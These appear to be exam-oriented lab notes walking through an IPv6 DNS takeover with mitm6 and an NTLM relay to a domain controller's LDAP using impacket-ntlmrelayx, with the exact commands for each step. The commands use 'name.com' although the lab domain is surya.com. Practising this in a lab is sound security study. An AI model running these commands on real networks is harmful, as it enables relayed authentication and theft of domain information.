# IPv6 Attack using mitm6

**Lab Setup (Domain: `surya.com` | IPv6 Enabled | All VMs pingable)**
- **DC / DNS (Windows Server 2016):** `192.168.10.1`
- **Victim Client (Windows 10):** `192.168.10.2`
- **Attacker (Kali Linux):** `192.168.10.3`

**Exam Key Points:** Exploits Windows' default **IPv6 prioritization** over IPv4 via **SLAAC** (auto-config via Router Advertisements). 
Chain: Spoof RAs > Hijack IPv6 DNS > Victim sets attacker as default DNS > DNS poisoning > Redirect HTTP traffic & relay NTLM auth to DC LDAP (`ntlmrelayx`) to dump domain info.

## 1. Start mitm6 (Kali — Tab 1 as Root)
`sudo mitm6 -i eth0 -d name.com`

## 2. Start NTLMRelayx to LDAP (Kali — Tab 2)
`sudo impacket-ntlmrelayx -t ldap://192.168.10.1 -wh name.com --no-da --no-acl -l loot0`

## 3. Check Kali IPv6 Address (Kali — Tab 3)
`ip a` > Note `eth0` link-local `inet6` address (e.g., `fe80::.../64`)

## 4. Verify DNS Poisoning (Windows 10 — CMD/PowerShell)
`ipconfig /all` > Confirm IPv6 **DNS Server** matches Kali's `inet6` > If not, run `ipconfig /renew6` & re-check

## 5. Trigger Authentication (Windows 10 — Browser)
Open Browser > Visit any HTTP URL (e.g., `http://anything.com`)

## 6. Verify LDAP Dump (Kali — Tab 2)
Confirm relay to `ldap://192.168.10.1` & `Domain info dumped into lootdir` (`loot0`) > If missed, `Ctrl + C` > Restart Tab 2 command > Re-trigger browser

The folder location will be = the terminal opening location (/root)
